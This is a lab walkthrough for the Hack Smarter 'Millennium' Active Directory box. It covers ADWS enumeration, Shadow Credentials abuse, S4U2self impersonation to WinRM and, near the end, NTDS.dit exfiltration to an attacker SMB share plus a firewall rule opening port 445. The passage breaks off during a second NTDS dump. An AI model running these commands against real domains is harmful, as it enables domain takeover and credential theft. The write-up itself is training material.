---
title: "Millennium 🎆"
date: 2026-11-30
summary: "A medium-difficulty Active Directory lab where SMB and LDAP are firewalled but Active Directory Web Services still answers on 9389, so SOAPHound.py maps a GenericAll and GenericWrite chain that SOAPy abuses with Shadow Credentials to reach the domain controller's machine account, whose S4U2self ticket opens WinRM as a Domain Admin for an ntdsutil copy of NTDS.dit."
platforms: ["Hack Smarter Labs"]
tags: ["Active Directory"]
difficulty: "Medium"
cover:
  image: "images/machine-card.png"
  alt: "Millennium machine card"
  hidden: true
---

In this walkthrough, we will be compromising Millennium, a medium-difficulty Active Directory lab from Hack Smarter Labs, starting from assumed-breach credentials for `tester` against a single domain controller, DC01. The client has firewalled SMB and LDAP since its last test, so NetExec over SMB and its BloodHound collector over LDAP both come back empty, but Active Directory Web Services (ADWS) still answers on port 9389. SOAPHound.py collects BloodHound data over ADWS, and the graph shows `Domain Users` holding `GenericAll` over `Sully`. SOAPy turns that into a Shadow Credentials attack, and Certipy turns the certificate into `Sully`'s NT hash. `Sully` holds `GenericWrite` over DC01's computer object, and the same attack gives us the `DC01$` machine account. secretsdump's DCSync as `DC01$` stalls on an SMB step the firewall blocks, so we use S4U2self to get a WinRM ticket to DC01 as `ATHENA`, a member of Domain Admins. From that shell, ntdsutil makes a copy of NTDS.dit that we send out over an outbound SMB connection, and secretsdump pulls every hash in the domain, including `krbtgt`.

![Millennium machine card](images/machine-card.png)

Created by: [ross](https://www.hacksmarter.org/courses/b27de94a-31a0-4af9-8551-c2f5407e3b7e)

Let's get started.

## Objective

Millennium Corp recently underwent a penetration test that revealed significant exposure through SMB and LDAP based attack paths. In response, the organization rapidly implemented host-based firewall restrictions and hardened traditional network services across the environment.

Believing these mitigations to be sufficient, Millennium Corp has commissioned a follow-up internal black box penetration assessment from the HackSmarter team under an assumed breach scenario.

As the operator, you are placed inside the corporate network. Traditional lateral movement paths such as SMB and LDAP are heavily restricted or monitored, forcing you to heavily rethink conventional Active Directory enumeration and attack strategies.

Your objective is to:

- Enumerate the environment under constrained network conditions
- Identify alternative attack surfaces beyond SMB and LDAP
- Escalate privileges to achieve full domain compromise and prove post compromise.

Millennium Corp believes their defenses have closed the gaps exposed in their previous assessment.

Your task is to prove otherwise.

**Starting Credentials**

```
tester:Pencil Testers
```

## Scope

**Target:** `10.1.235.86`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.1.235.86 -- -sC -sV
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-11-28 21:57:15Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: MILLENNIUM.CORP, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.MILLENNIUM.CORP
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.MILLENNIUM.CORP
| Issuer: commonName=MILLENNIUM-DC01-CA/domainComponent=MILLENNIUM
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-06-18T14:23:05
| Not valid after:  2027-06-18T14:23:05
| MD5:     38ba 95db 2ba3 5184 e790 56ed 5302 5b97
| SHA-1:   6899 b029 f564 f8a4 5cea d0f0 8c72 df5d 3cb0 7921
| SHA-256: e073 61c8 2ac1 f511 66fa 0134 02f4 bb6e 8b9e 6976 b317 9cb3 5f14 07a8 e906 8274
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: MILLENNIUM.CORP, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.MILLENNIUM.CORP
| Issuer: commonName=DC01.MILLENNIUM.CORP
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-11-26T03:46:55
| Not valid after:  2027-05-28T03:46:55
| MD5:     162e 45f1 a4bb 4898 3f29 14cb 3824 78f1
| SHA-1:   71c4 5531 0239 9af9 cd98 412c c97d 7e42 7f98 a890
| SHA-256: a3a7 0162 12a1 37be 974f 14a6 68dc ec45 07d7 7ce2 3ebc 5f4a 46fa b903 8196 3025
| rdp-ntlm-info: 
|   Target_Name: MILLENNIUM
|   NetBIOS_Domain_Name: MILLENNIUM
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: MILLENNIUM.CORP
|   DNS_Computer_Name: DC01.MILLENNIUM.CORP
|   DNS_Tree_Name: MILLENNIUM.CORP
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-28T21:58:05+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
53867/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
53878/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53892/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53907/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53924/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Most of the standard domain controller ports are here: DNS on 53, Kerberos on 88, the global catalog on 3268 and 3269, RDP on 3389, and WinRM on 5985, with ADWS on 9389 as well. LDAP on 389, LDAPS on 636, and SMB on 445 do not appear, which matches the firewall changes in the brief. The global catalog's LDAP banner gives us the domain as `MILLENNIUM.CORP`. The certificate and RDP NTLM info confirm the hostname as `DC01.MILLENNIUM.CORP`. The global catalog certificate is issued by `MILLENNIUM-DC01-CA`, a CA in the domain. We add both to `/etc/hosts` before continuing.

## SMB Enumeration

The brief says SMB and LDAP are restricted or monitored, so we confirm what that means in practice before looking elsewhere. We check the starting credentials and list shares with NetExec.

```
nxc smb 10.1.235.86 -u 'tester' -p 'Pencil Testers' --shares
```

![NetExec SMB timeout](images/nxc-smb-timeout.png)

*NetExec against DC01 returning no output over SMB*

The connection hangs and returns nothing, which fits 445 missing from the scan.

## LDAP Enumeration

We try a BloodHound collection over LDAP with NetExec next.

```
nxc ldap 10.1.235.86 -u 'tester' -p 'Pencil Testers' --bloodhound --collection All
```

![NetExec LDAP BloodHound failure](images/nxc-ldap-bloodhound-fail.png)

*NetExec's LDAP BloodHound collection returning no output against DC01*

This fails as well, since NetExec connects to LDAP on 389 by default. Both paths the brief warned about are closed, so we look back at the scan for something else.

## ADWS (Port 9389)

Active Directory Web Services runs on every domain controller by default as the backend for the ActiveDirectory PowerShell module, and serves the directory over SOAP on 9389, carried in .NET Message Framing, the `mc-nmf` banner in the scan. It answers the same queries LDAP does and accepts the same attribute writes, so a firewall that blocks 389 but leaves 9389 open still leaves the directory readable, and writable wherever our account holds rights. [HackTricks](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/adws-enumeration.html) covers ADWS enumeration and points to two Python tools: [SOAPHound.py](https://github.com/j4s0nmo0n/Soaphound.py), a BloodHound collector, and [SOAPy](https://github.com/logangoins/soapy), which handles enumeration and several AD attacks over ADWS. We install both with pipx.

```
pipx install git+https://github.com/logangoins/SOAPy
```

```
pipx install soaphound-py
```

## BloodHound Enumeration

SOAPHound.py takes the same credentials and writes a BloodHound zip.

```
soaphound -c Default -u 'tester' -p 'Pencil Testers' -d MILLENNIUM.CORP -dc DC01.MILLENNIUM.CORP -dc-ip 10.1.235.86 -op MILLENNIUM --zip
```

```
     .oooooo..o                                oooo                                                .o8                             
    d8P'    `Y8                                `888                                               "888                             
    Y88bo.       .ooooo.   .oooo.   oo.ooooo.   888 .oo.    .ooooo.  oooo  oooo  ooo. .oo.    .oooo888      oo.ooooo.  oooo    ooo 
     `"Y8888o.  d88' `88b `P  )88b   888' `88b  888P"Y88b  d88' `88b `888  `888  `888P"Y88b  d88' `888       888' `88b  `88.  .8'  
         `"Y88b 888   888  .oP"888   888   888  888   888  888   888  888   888   888   888  888   888       888   888   `88..8'   
    oo     .d8P 888   888 d8(  888   888   888  888   888  888   888  888   888   888   888  888   888  .o.  888   888    `888'    
    8""88888P'  `Y8bod8P' `Y888""8o  888bod8P' o888o o888o `Y8bod8P'  `V88V"V8P' o888o o888o `Y8bod88P" Y8P  888bod8P'     .8'     
                                     888                                                                     888       .o..P'      
                                    o888o                                                                   o888o      `Y8P'       
                                                                                                        (made by @belettet1m0ree)
    
[INFO] Initiating SOAPHound cache generation to ./Cache.json...
[INFO] Cache.json saved to ./Cache.json
[INFO] Start collecting ...
[INFO] Domains collected : 1
[INFO] Containers collected : 19
[INFO] GPOs collected : 2
[WARNING] Query '(objectClass=msWMI-Som)' returned 0 objects
[INFO] WMI filters collected : 0
[WARNING] Query '(objectClass=trustedDomain)' returned 0 objects
[INFO] Trusts collected: 0
Number of trusts collected: 0
[WARNING] SYSVOL SMB connection failed (DC01.MILLENNIUM.CORP): [Errno Connection error (DC01.MILLENNIUM.CORP:445)] timed out
[INFO] SYSVOL unreachable — GPOChanges will be empty
[INFO] OUs collected : 4
[INFO] Groups collected : 48
[INFO] Users collected : 6
[INFO] Computers collected: 1

========== Summary of session users connected on machines ==========
====================================================
Zip file created at : 20261128164559_bloodhound.zip
[+] Collection completed in 18.8s
```

![SOAPHound.py collection](images/soaphound-collection.png)

*SOAPHound.py collecting users, groups, computers, and GPOs over ADWS, with only the SYSVOL step failing on 445*

Everything comes back over ADWS except GPO changes, which need SYSVOL over SMB. We import the zip into BloodHound, and `Domain Users`, which includes `tester`, holds `GenericAll` over `Sully`.

![BloodHound GenericAll](images/bloodhound-genericall.png)

*BloodHound GenericAll: Domain Users over Sully*

## Access as Sully

`GenericAll` gives us full control of `Sully`, which includes writing its attributes. SOAPy can make that write over ADWS. Shadow Credentials uses that write to add a public key we generate to `Sully`'s `msDS-KeyCredentialLink` attribute, which lists the keys an account can sign in with in place of a password. We then authenticate as `Sully` over PKINIT, the Kerberos extension that lets a certificate stand in for a password, using the matching private key. SOAPy generates the key pair and a self-signed certificate, writes the public key to the attribute, and saves the certificate and private key to a PFX.

```
SOAPy MILLENNIUM.CORP/tester:'Pencil Testers'@DC01.MILLENNIUM.CORP --shadow-creds add --shadow-target sully
```

```
  ____   ___    _    ____        
 / ___| / _ \  / \  |  _ \ _   _ 
 \___ \| | | |/ _ \ | |_) | | | |
  ___) | |_| / ___ \|  __/| |_| |
 |____/ \___/_/   \_\_|    \__, |
                           |___/ 
v1.0.0-dev
@_logangoins
github.com/jlevere

[*] Searching for target account: sully
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Enumeration
[+] Target found: CN=Sully,OU=ITOps,OU=Departments,DC=MILLENNIUM,DC=CORP
[*] Generating certificate...
[+] Certificate generated
[*] Generating KeyCredential...
[+] KeyCredential generated with DeviceID: 5dc0e6dd-21af-8635-6441-7b74d0965cf3
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Enumeration
[*] Updating msDS-KeyCredentialLink attribute...
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Resource
[+] Successfully updated msDS-KeyCredentialLink
[*] No filename provided, using: IvJU31QZ
[*] No password provided, using: bDXwS6TBNLrwz92ria5N
/home/kali/tools/SOAPy/src/shadow_credentials.py:145: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] Saved PFX certificate: IvJU31QZ.pfx
[+] PFX password: bDXwS6TBNLrwz92ria5N
```

![SOAPy Shadow Credentials on Sully](images/soapy-shadow-sully.png)

*SOAPy writing a KeyCredential to Sully's msDS-KeyCredentialLink over ADWS and saving the PFX*

Certipy authenticates with the PFX.

```
certipy-ad auth -pfx IvJU31QZ.pfx -password bDXwS6TBNLrwz92ria5N -dc-ip 10.1.235.86 -domain MILLENNIUM.CORP -username sully
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

/usr/lib/python3/dist-packages/certipy/lib/certificate.py:662: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  return pkcs12.load_key_and_certificates(pfx, password)[:-1]
[*] Certificate identities:
[*]     No identities found in this certificate
[!] Could not find identity in the provided certificate
[*] Using principal: 'sully@millennium.corp'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'sully.ccache'
[*] Wrote credential cache to 'sully.ccache'
[*] Trying to retrieve NT hash for 'sully'
[*] Got hash for 'sully@millennium.corp': aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e
```

![Certipy PKINIT for Sully](images/certipy-auth-sully.png)

*Certipy PKINIT: TGT and NT hash recovered for Sully*

Certipy reports no identity in the certificate, because SOAPy's self-signed certificate carries no UPN, and uses the `-username` we gave it. That gives us `Sully`'s NT hash, `7824282ac1df535de6726dac2b68556e`. Certipy gets that hash by requesting a Kerberos ticket to itself and reading the credential blob out of the ticket's PAC. It also saves a TGT to `sully.ccache`.

Back in BloodHound, `Sully` holds `GenericWrite` over DC01's computer object.

![BloodHound GenericWrite](images/bloodhound-genericwrite.png)

*BloodHound GenericWrite: Sully over DC01*

## Access as DC01$

`GenericWrite` does not allow a password reset, only attribute writes, and that covers `msDS-KeyCredentialLink`, so we run the same attack against `DC01$`. This time we authenticate with `Sully`'s ticket, so we export the credential cache and pass `-k`.

```
export KRB5CCNAME=sully.ccache
```

```
SOAPy MILLENNIUM.CORP/sully@DC01.MILLENNIUM.CORP -k --shadow-creds add --shadow-target 'DC01$'
```

```
  ____   ___    _    ____        
 / ___| / _ \  / \  |  _ \ _   _ 
 \___ \| | | |/ _ \ | |_) | | | |
  ___) | |_| / ___ \|  __/| |_| |
 |____/ \___/_/   \_\_|    \__, |
                           |___/ 
v1.0.0-dev
@_logangoins
github.com/jlevere

[*] Searching for target account: DC01$
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Enumeration
[+] Target found: CN=DC01,OU=Domain Controllers,DC=MILLENNIUM,DC=CORP
[*] Generating certificate...
[+] Certificate generated
[*] Generating KeyCredential...
[+] KeyCredential generated with DeviceID: 30dfe50c-770f-f514-7973-951516fe6ff7
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Enumeration
[*] Updating msDS-KeyCredentialLink attribute...
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Resource
[+] Successfully updated msDS-KeyCredentialLink
[*] No filename provided, using: xefDNTOr
[*] No password provided, using: P9NOaHajHFxBf0UgYsri
/home/kali/tools/SOAPy/src/shadow_credentials.py:145: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] Saved PFX certificate: xefDNTOr.pfx
[+] PFX password: P9NOaHajHFxBf0UgYsri
```

![SOAPy Shadow Credentials on DC01$](images/soapy-shadow-dc01.png)

*SOAPy writing a KeyCredential to DC01$ with Sully's Kerberos ticket*

We authenticate with the new PFX the same way.

```
certipy-ad auth -pfx xefDNTOr.pfx  -password 'P9NOaHajHFxBf0UgYsri'  -dc-ip 10.1.235.86 -domain MILLENNIUM.CORP -username 'DC01$'
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

/usr/lib/python3/dist-packages/certipy/lib/certificate.py:662: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  return pkcs12.load_key_and_certificates(pfx, password)[:-1]
[*] Certificate identities:
[*]     No identities found in this certificate
[!] Could not find identity in the provided certificate
[*] Using principal: 'dc01$@millennium.corp'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
File 'dc01.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): Y
[*] Wrote credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
[*] Got hash for 'dc01$@millennium.corp': aad3b435b51404eeaad3b435b51404ee:b4bca2e5f88c80bb852f019f20540f28
```

![Certipy PKINIT for DC01$](images/certipy-auth-dc01.png)

*Certipy PKINIT: TGT and NT hash recovered for DC01$*

We control the domain controller's machine account, with a TGT in `dc01.ccache` and the NT hash `b4bca2e5f88c80bb852f019f20540f28`. Domain controllers hold the replication rights DCSync needs, and BloodHound shows `GetChangesAll` over the domain through `DC01$`'s membership in `Domain Controllers`.

![BloodHound GetChangesAll](images/bloodhound-getchangesall.png)

*BloodHound GetChangesAll: Domain Controllers over MILLENNIUM.CORP*

We point impacket-secretsdump at DC01 with the `DC01$` ticket.

```
export KRB5CCNAME=dc01.ccache
```

```
impacket-secretsdump -k -no-pass dc01.millennium.corp -ntds NTDS
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user
[*] Cleaning up...                     
```

![secretsdump DRSUAPI failure](images/secretsdump-drsuapi-fail.png)

*impacket-secretsdump as DC01$ stopping before the dump, pointing at SPN target name validation*

The hint is misleading: impacket prints it whenever its SMB setup fails while it holds a Kerberos ticket, and a full dump lists accounts over SAMR (Security Account Manager Remote), a named pipe on 445, before replicating each one. With 445 blocked it stops with nothing, so we look for a way onto the host instead.

## Access as ATHENA

BloodHound shows two members of `Domain Admins`, `Administrator` and `ATHENA`.

![BloodHound Domain Admins](images/bloodhound-domain-admins.png)

*BloodHound showing ATHENA membership in Domain Admins*

S4U2self, part of S4U (Service for User), lets a service account ask the KDC (Key Distribution Center) for a ticket to itself on behalf of any user, with no credentials for that user, and since every SPN on DC01 is registered to `DC01$`, a ticket it requests for itself as `ATHENA` is a valid ticket to DC01 as `ATHENA`. `-self` stops at S4U2self, so `-spn` is ignored, and `-altservice` rewrites the service name to `HTTP/DC01.MILLENNIUM.CORP`, the SPN WinRM uses. The service name sits outside the ticket's encrypted part, and the ticket is encrypted with `DC01$`'s key, which covers every SPN on the host, so the rewrite holds.

```
impacket-getST -spn HTTP/DC01.MILLENNIUM.CORP -impersonate athena -dc-ip 10.1.235.86 -k -no-pass 'MILLENNIUM.CORP/DC01$' -self -altservice HTTP/DC01.MILLENNIUM.CORP
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Impersonating athena
[*] When doing S4U2self only, argument -spn is ignored
[*] Requesting S4U2self
[*] Changing service from DC01$@MILLENNIUM.CORP to HTTP/DC01.MILLENNIUM.CORP@MILLENNIUM.CORP
[*] Saving ticket in athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache
```

![getST S4U2self as ATHENA](images/getst-s4u2self.png)

*impacket-getST requesting an S4U2self ticket as ATHENA and rewriting the service to HTTP/DC01*

## Shell as ATHENA

We export the new ticket and connect to WinRM with Kerberos, naming the realm with `-r`.

```
export KRB5CCNAME=athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache
```

```
evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP
```

```
whoami /all
```

```
*Evil-WinRM* PS C:\Users\ATHENA\Documents> whoami /all

USER INFORMATION
----------------

User Name         SID
================= ==============================================
millennium\athena S-1-5-21-1691246242-3114514786-1121500304-1106

GROUP INFORMATION
-----------------

Group Name                                        Type             SID                                           Attributes
================================================= ================ ============================================= ===============================================================
Everyone                                          Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                                     Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access        Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access           Alias            S-1-5-32-574                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                            Alias            S-1-5-32-544                                  Mandatory group, Enabled by default, Enabled group, Group owner
NT AUTHORITY\NETWORK                              Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                  Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                    Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
MILLENNIUM\Domain Admins                          Group            S-1-5-21-1691246242-3114514786-1121500304-512 Mandatory group, Enabled by default, Enabled group
Service asserted identity                         Well-known group S-1-18-2                                      Mandatory group, Enabled by default, Enabled group
MILLENNIUM\Denied RODC Password Replication Group Alias            S-1-5-21-1691246242-3114514786-1121500304-572 Mandatory group, Enabled by default, Enabled group, Local Group
Mandatory Label\High Mandatory Level              Label            S-1-16-12288

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled
```

![Evil-WinRM as ATHENA](images/evil-winrm-athena.png)

*Evil-WinRM on DC01 as ATHENA, with Domain Admins membership and a high-integrity token*

We have a shell on DC01 as `ATHENA`, a Domain Admin with a high-integrity token.

## NTDS Dump

445 does not answer from Kali, but nothing so far shows DC01 blocked from making SMB connections out, so we start a share on our Kali box with impacket-smbserver. A username and password are set because Windows refuses guest access to SMB2 shares by default.

```
impacket-smbserver share ./ -smb2support -username 0xB1rd -password 0xB1rd
```

From the Evil-WinRM session, we map the share.

```
net use \\10.200.118.15\share /user:0xB1rd 0xB1rd
```

```
The command completed successfully.
```

The mapping succeeds, so outbound SMB is open.

NTDS.dit is locked while AD runs, so we copy it with ntdsutil's Install from Media (IFM) option, which takes a shadow copy snapshot and writes a consistent copy of the database from it. This needs administrative rights on the DC, which `ATHENA` has through `Domain Admins`.

```
ntdsutil "activate instance ntds" "ifm" "create full C:\ProgramData\NTDS" quit quit
```

![ntdsutil IFM](images/ntdsutil-ifm.png)

*ntdsutil creating a full IFM copy of NTDS.dit in C:\ProgramData\NTDS*

We copy the database to our share.

```
copy "C:\ProgramData\NTDS\Active Directory\ntds.dit" \\10.200.118.15\share\
```

NTDS.dit encrypts its hashes with a password encryption key (PEK), and the PEK is itself encrypted with the boot key, which lives in the SYSTEM hive. IFM already copied that hive into `C:\ProgramData\NTDS\registry`, so we send it across as well.

```
copy C:\ProgramData\NTDS\registry\SYSTEM \\10.200.118.15\share\
```

With both files on Kali, secretsdump parses them offline with `LOCAL`.

```
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0xd47dad50d8f833994cb60e80f24afb62
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: c1f0243ae205440f233ee1f974ab5298
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:b4bca2e5f88c80bb852f019f20540f28:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5c72593d9552612093430f0b40d112bc:::
MILLENNIUM.CORP\tester:1105:aad3b435b51404eeaad3b435b51404ee:879aa860ba74fd41c5c05addd70a1a77:::
MILLENNIUM.CORP\ATHENA:1106:aad3b435b51404eeaad3b435b51404ee:ab3771ce4ec53c16e4feae2b331cb9fe:::
MILLENNIUM.CORP\Sully:1107:aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hmac-sha1-96:2a7a5acaa6590b40d8507ad65062781ee73f725db837a1e8e07a1cddea713457
Administrator:aes128-cts-hmac-sha1-96:07bfd4e01e34761f1989fd87e5ecc202
Administrator:des-cbc-md5:29fdb03dfb687973
DC01$:aes256-cts-hmac-sha1-96:fbca99a5da41589a0b3f8fdf2eedaafaf16d6334099f25c5f4f36349b197a464
DC01$:aes128-cts-hmac-sha1-96:c40d775ae6179c704c57106416b12f31
DC01$:des-cbc-md5:0486fd893894b5ec
krbtgt:aes256-cts-hmac-sha1-96:077930317258126e4359ad393948a99207c6fbf0ba8b8537e7a6a99fe3f14427
krbtgt:aes128-cts-hmac-sha1-96:8b06a2e16ccf1e64ce3f8aeb55cdf18f
krbtgt:des-cbc-md5:efbcb5cd23cb9440
MILLENNIUM.CORP\tester:aes256-cts-hmac-sha1-96:17c5cd7dcb533fb7b4b8716c54bcbe3a31f8f3073dc38458bd0d021c0fd783ad
MILLENNIUM.CORP\tester:aes128-cts-hmac-sha1-96:2a2bce29cdb27378396ddb6a0f4ee48f
MILLENNIUM.CORP\tester:des-cbc-md5:2acb621ff43ec794
MILLENNIUM.CORP\ATHENA:aes256-cts-hmac-sha1-96:6ce3202ada51200a43d2425ce8ff448dc7dc8a3d27c179d2689c82a1d3d1a2b4
MILLENNIUM.CORP\ATHENA:aes128-cts-hmac-sha1-96:6c4a3e8d34ff491109328e01668eb854
MILLENNIUM.CORP\ATHENA:des-cbc-md5:cdb315541ff7f23b
MILLENNIUM.CORP\Sully:aes256-cts-hmac-sha1-96:9d5eaff70d67dbe435e736c667b6bf85c0ad5275dd4749f5adda52358ca46d4d
MILLENNIUM.CORP\Sully:aes128-cts-hmac-sha1-96:8251c7b654fd7a7e4828d8bd8fee698b
MILLENNIUM.CORP\Sully:des-cbc-md5:460d79ce04f4bfc1
[*] Cleaning up... 
```

We have every hash in the domain, including `krbtgt`'s NT hash, `5c72593d9552612093430f0b40d112bc`, which completes the objective. `krbtgt`'s key encrypts every TGT the domain issues, so its hash lets us forge a ticket for any account.

![secretsdump LOCAL](images/secretsdump-local.png)

*impacket-secretsdump parsing the IFM copy of NTDS.dit offline, with the krbtgt hash recovered*

## NTDS Dump (Alternate Path)

A second way to compromise the domain from the same shell skips the file copy and dumps NTDS over the network instead. As a Domain Admin, `ATHENA` can add a firewall rule opening 445.

```
netsh advfirewall firewall add rule name="SMB Open" dir=in action=allow protocol=tcp localport=445 remoteip=any
```

```
Ok.
```

![netsh firewall rule](images/netsh-firewall-rule.png)

*netsh in the Evil-WinRM session as ATHENA adding an inbound rule that allows TCP 445 from any address*

NetExec then dumps NTDS with `ATHENA`'s ticket. The cache only holds an HTTP ticket, but impacket rewrites its service name for SMB the same way `-altservice` did.

NetExec never touches NTDS.dit directly. It asks the DC to replicate every account, the same way domain controllers sync with each other, which is why administrative rights on the DC are all we need.

```
nxc smb DC01.MILLENNIUM.CORP --use-kcache --ntds
```

```
SMB         DC01.MILLENNIUM.CORP 445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:MILLENNIUM.CORP) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         DC01.MILLENNIUM.CORP 445    DC01             [+] MILLENNIUM.CORP\athena from ccache (Pwn3d!)
SMB         DC01.MILLENNIUM.CORP 445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         DC01.MILLENNIUM.CORP 445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
SMB         DC01.MILLENNIUM.CORP 445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
